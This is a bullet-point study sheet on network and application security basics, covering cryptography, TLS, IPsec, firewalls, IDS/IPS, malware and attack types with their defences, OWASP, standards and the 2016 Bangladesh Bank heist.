- **MAC/HMAC:** integrity + authentication, no non-repudiation. **Digital signature:** + non-repudiation.
- **Certificate:** X.509, issued by CA, revocation via CRL/OCSP. Chain: Root → Intermediate → Leaf.
- **TLS:** asymmetric for key exchange/auth, symmetric for data. HTTPS port 443. TLS 1.3 = 1-RTT, PFS mandatory.
- **IPsec:** AH (auth only), ESP (encryption + auth); transport vs tunnel; IKE. Ports: IKE UDP 500/4500.
- **Firewall:** packet filter (stateless) → stateful → proxy (L7) → NGFW. WAF for web apps. DMZ hosts public servers.
- **IDS** detects (passive), **IPS** blocks (inline). Signature vs anomaly. False positive = false alarm; false negative = missed attack.
- **Malware:** virus (host file), worm (self-spreads), trojan (disguised), ransomware (encrypts), rootkit (hides), logic bomb (trigger), botnet (zombies).
- **Phishing family:** spear (targeted), whaling (executives), vishing (voice), smishing (SMS), pharming (DNS redirection).
- **DoS:** SYN flood (half-open), Smurf (ICMP broadcast), amplification (DNS/NTP). DDoS = botnet.
- **MITM:** ARP spoofing, rogue AP. **Replay:** use nonces/timestamps.
- **SQLi** → prepared statements. **XSS** (stored/reflected/DOM) → output encoding + CSP + HttpOnly. **CSRF** → tokens + SameSite.
- **OWASP Top 10 (2021):** A01 Broken Access Control, A02 Cryptographic Failures, A03 Injection.
- **Buffer overflow** → ASLR, DEP/NX, stack canaries.
- **Standards:** ISO/IEC 27001 (ISMS), PCI DSS (cards), NIST CSF (Identify, Protect, Detect, Respond, Recover).
- **Bangladesh Bank heist (Feb 2016):** ≈ USD 81 million stolen via fraudulent SWIFT messages; malware on bank systems; attributed to Lazarus group.
